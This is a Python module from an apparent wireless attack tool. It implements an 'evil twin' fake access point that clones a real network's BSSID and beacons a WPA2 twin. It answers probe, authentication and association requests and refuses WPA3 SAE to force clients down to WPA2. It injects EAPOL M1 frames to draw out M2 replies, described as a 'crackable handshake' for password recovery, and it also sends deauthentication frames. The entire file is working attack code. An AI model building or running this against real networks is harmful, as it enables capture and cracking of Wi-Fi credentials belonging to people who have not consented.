"""FakeAP: the WPA2 twin's beacon + responder + per-client state (mechanism only, no UI/log).

Owns the decoy-channel interface: enters active monitor as the cloned BSSID, beacons the WPA2 twin,
answers probe/auth/assoc, and crafts + injects M1 with a fresh per-client ANonce. It emits nothing
to the UI. The campaign polls ``stats`` for the activity log and reads the sink for the
crackable-handshake stop condition. Each M1 is passed to ``record_m1`` (the campaign seeds the sink)
*before* it is injected, so an immediate M2 already has its donor.
"""
from __future__ import annotations

import asyncio
import enum
import logging
import os
import time
from dataclasses import dataclass, field
from typing import Callable, Dict, Optional

from wifit3.dot11 import build_deauth
from wifit3.dot11.ap import (
    BssConfig, Encryption, auth_resp, assoc_resp, build_beacon, build_probe_response, eapol_m1,
)
from wifit3.dot11.mac import mac_to_str
from wifit3.dot11.packet import AssocRequestPacket, EapolPacket, Packet
from wifit3.dot11.rsn import SAE_AKM_SUITES

logger = logging.getLogger(__name__)

_BEACON_PERIOD_S = 100 * 1024 / 1_000_000       # 100 TU
_STATUS_INVALID_PMKID = 53
_STATUS_NOT_SUPPORTED_AUTH_ALG = 13
_AUTH_ALG_SAE = 3
_EAPOL_KEY_TIMEOUT_FIRST_S = 0.1                # hostapd wpa_auth.c eapol_key_timeout_first
_EAPOL_KEY_TIMEOUT_SUBSEQ_S = 1.0               # hostapd wpa_auth.c eapol_key_timeout_subseq
_WPA_PAIRWISE_UPDATE_COUNT = 4                  # hostapd ap_config.c: M1 sends per 4-way


class ClientPhase(enum.IntEnum):
    AUTHED = 1
    ASSOCED = 2
    GOT_M2 = 3


@dataclass
class ClientProgress:
    phase: ClientPhase
    anonce: bytes = b""
    replay: int = 1


@dataclass
class FakeApStats:
    probes_direct: int = 0
    probes_wildcard: int = 0
    auth: int = 0
    assoc: int = 0
    m2: int = 0
    clients: Dict[str, ClientProgress] = field(default_factory=dict)


class FakeAP:
    def __init__(self, twin_iface, bss: BssConfig, tsf_zero: float,
                 rx_source=None, record_m1: Optional[Callable[[bytes], None]] = None):
        self.iface = twin_iface
        self.bss = bss
        self.tsf_zero = tsf_zero
        self.rx_source = rx_source
        self.record_m1 = record_m1 or (lambda _frame: None)
        self.stats = FakeApStats()
        self._running = False
        self._in_active_monitor = False
        self._rx_registered = False
        self._beacon_task: Optional[asyncio.Task] = None
        self._m1_tasks: Dict[str, asyncio.Task] = {}

    # ----- lifecycle ---------------------------------------------------------

    async def start(self) -> None:
        if self.iface.current_channel != self.bss.channel:
            await self.iface.set_channel(self.bss.channel)
        active_monitor_mac = await self.iface.set_fake_mac(self.bss.bssid, self.bss.bssid)
        self._in_active_monitor = active_monitor_mac is not None
        if self.rx_source is not None:
            self.rx_source.register_rx_callback(self.on_rx)
            self._rx_registered = True
        self._running = True
        self._beacon_task = asyncio.create_task(self._beacon_loop())

    async def stop(self) -> None:
        """Idempotent teardown: drop the RX hook, reap the beacon and M1 tasks,
        clear the fake MAC."""
        self._running = False
        error = None
        if self._rx_registered:
            self._rx_registered = False
            try:
                self.rx_source.unregister_rx_callback(self.on_rx)
            except Exception as exc:
                error = exc
        tasks = list(self._m1_tasks.values())
        self._m1_tasks.clear()
        beacon_task, self._beacon_task = self._beacon_task, None
        if beacon_task is not None:
            tasks.append(beacon_task)
        for task in tasks:
            task.cancel()
            try:
                await task
            except asyncio.CancelledError:
                pass
            except Exception as exc:
                error = error or exc
        if self._in_active_monitor:
            self._in_active_monitor = False
            try:
                await self.iface.clear_fake_mac()
            except Exception as exc:
                error = error or exc
        if error is not None:
            raise error

    async def _beacon_loop(self) -> None:
        failing = False
        while self._running:
            try:
                await self.iface.send_no_wait(build_beacon(self.bss, self._tsf()))
                failing = False
            except Exception:
                if not failing:            # one log per run of failures, not 10/s
                    logger.exception("FakeAP beacon send failed; still beaconing")
                failing = True
            await asyncio.sleep(_BEACON_PERIOD_S)

    def _tsf(self) -> int:
        """Our BSS's elapsed microseconds, counted from ``tsf_zero``."""
        return int((time.monotonic() - self.tsf_zero) * 1_000_000)

    # ----- responder (sync; injects via _tx) ---------------------------------

    def on_rx(self, pkt: Packet) -> None:
        raw = pkt.raw
        if len(raw) < 24:
            return
        client = raw[10:16]
        if pkt.type == "eapol":
            if raw[4:10] == self.bss.bssid:            # an M2 to us, not the real AP on this channel
                self._on_m2(pkt, client)
            return
        if pkt.type_id == 2:                            # a data frame to us from a STA not associated
            if pkt.to_ds and raw[4:10] == self.bss.bssid and not self._associated(client):
                self._on_stray_data(client)
            return
        if pkt.type_id != 0:
            return
        subtype = pkt.subtype_id
        if subtype == 0x04:                             # probe request
            self._on_probe(pkt, client)
        elif raw[4:10] != self.bss.bssid:              # auth/assoc must be addressed to us
            return
        elif subtype == 0x0B:                           # authentication
            self._on_auth(raw, client)
        elif subtype in (0x00, 0x02):                   # (re)association request
            self._on_assoc(pkt, client)

    def _associated(self, client: bytes) -> bool:
        rec = self.stats.clients.get(mac_to_str(client))
        return rec is not None and rec.phase >= ClientPhase.ASSOCED

    def _on_stray_data(self, client: bytes) -> None:
        """Deauth every data frame from a STA not associated with us, reason 7 (class-3 frame from a
        nonassociated STA), as hostapd does."""
        logger.info("<- Data from unassociated %s; -> Deauth reason 7", mac_to_str(client))
        self._tx(build_deauth(client, self.bss.bssid, self.bss.bssid, 7))

    def _on_probe(self, pkt, client: bytes) -> None:
        if not pkt.ssid_bytes:                    # wildcard: an empty SSID element
            self.stats.probes_wildcard += 1
            logger.debug("<- Probe Req (wildcard) from %s; -> Probe Resp", mac_to_str(client))
        elif pkt.ssid_bytes == self.bss.ssid:
            self.stats.probes_direct += 1
            logger.info("<- Probe Req for our SSID from %s; -> Probe Resp", mac_to_str(client))
        else:
            logger.debug("<- Probe Req for %r from %s; ignored", pkt.ssid_bytes, mac_to_str(client))
            return
        self._tx(build_probe_response(self.bss, client, self._tsf()))

    def _on_auth(self, raw: bytes, client: bytes) -> None:
        self.stats.auth += 1
        self._cancel_m1(mac_to_str(client))
        if int.from_bytes(raw[24:26], "little") == _AUTH_ALG_SAE:
            # Refuse SAE as an AP without it does (hostapd: sequence 2, status 13).
            logger.info("<- Auth Req (SAE) from %s; -> Auth Resp status %d (SAE unsupported)",
                        mac_to_str(client), _STATUS_NOT_SUPPORTED_AUTH_ALG)
            self._tx(auth_resp(self.bss.bssid, client, algorithm=_AUTH_ALG_SAE,
                               status=_STATUS_NOT_SUPPORTED_AUTH_ALG))
            return
        self._advance(mac_to_str(client), ClientPhase.AUTHED)
        logger.info("<- Auth Req from %s; -> Auth Resp status 0", mac_to_str(client))
        self._tx(auth_resp(self.bss.bssid, client))

    def _on_assoc(self, pkt: Packet, client: bytes) -> None:
        self.stats.assoc += 1
        cs = mac_to_str(client)
        self._cancel_m1(cs)
        reassoc = pkt.subtype_id == 0x02
        kind = "Reassoc" if reassoc else "Assoc"
        if isinstance(pkt, AssocRequestPacket) and pkt.assoc_akm in SAE_AKM_SUITES:
            # SAE after our open auth means a cached SAE key we don't hold: refuse it, as hostapd does.
            logger.info("<- %s Req (SAE AKM) from %s; -> %s Resp status %d (invalid PMKID)",
                        kind, cs, kind, _STATUS_INVALID_PMKID)
            self._tx(assoc_resp(self.bss, client, status=_STATUS_INVALID_PMKID, reassoc=reassoc))
            return
        self._advance(cs, ClientPhase.ASSOCED)
        logger.info("<- %s Req from %s; -> %s Resp status 0, AID 1", kind, cs, kind)
        response = assoc_resp(self.bss, client, reassoc=reassoc)
        if self.bss.encryption is Encryption.OPEN:      # an open BSS never runs a 4-way
            self._tx(response)
            return
        anonce = os.urandom(32)
        rec = self.stats.clients[cs]
        rec.anonce, rec.replay = anonce, 1
        m1 = eapol_m1(self.bss.bssid, client, anonce, replay=1)
        self.record_m1(m1)
        logger.info("-> M1 to %s (ANonce %s..., replay 1)", cs, anonce[:4].hex())
        self._m1_tasks[cs] = asyncio.create_task(self._send_m1(client, rec, (response, m1)))

    async def _send_m1(self, client: bytes, rec: ClientProgress, first_frames: tuple[bytes, ...]) -> None:
        """Send the (re)assoc response and M1, then resend M1 until an M2 cancels this, as hostapd
        does: same ANonce, replay counter + 1."""
        await self._send_in_order(first_frames)
        for send in range(2, _WPA_PAIRWISE_UPDATE_COUNT + 1):
            await asyncio.sleep(_EAPOL_KEY_TIMEOUT_FIRST_S if send == 2 else _EAPOL_KEY_TIMEOUT_SUBSEQ_S)
            rec.replay += 1
            m1 = eapol_m1(self.bss.bssid, client, rec.anonce, replay=rec.replay)
            self.record_m1(m1)
            logger.info("-> M1 resend %d/%d to %s (replay %d)", send,
                        _WPA_PAIRWISE_UPDATE_COUNT, mac_to_str(client), rec.replay)
            await self.iface.send_no_wait(m1)
        self._m1_tasks.pop(mac_to_str(client), None)

    def _cancel_m1(self, client: str) -> None:
        task = self._m1_tasks.pop(client, None)
        if task is not None:
            task.cancel()

    def _on_m2(self, pkt, client: bytes) -> None:
        if not isinstance(pkt, EapolPacket) or pkt.msg_num != 2:
            return
        cs = mac_to_str(client)
        self._cancel_m1(cs)
        rec = self.stats.clients.get(cs)
        if rec is not None and rec.phase >= ClientPhase.GOT_M2:
            return
        self.stats.m2 += 1
        logger.info("<- M2 from %s (SNonce %s...)", cs, (pkt.nonce or b"")[:4].hex())
        self._advance(cs, ClientPhase.GOT_M2)

    def _advance(self, client: str, phase: ClientPhase) -> None:
        rec = self.stats.clients.get(client)
        if rec is None:
            self.stats.clients[client] = ClientProgress(phase=phase)
        elif phase > rec.phase:
            rec.phase = phase

    def _tx(self, *frames: bytes) -> None:
        """Inject ``frames`` in order, each handed to the driver before the next."""
        asyncio.create_task(self._send_in_order(frames))

    async def _send_in_order(self, frames: tuple[bytes, ...]) -> None:
        for frame in frames:
            await self.iface.send_no_wait(frame)
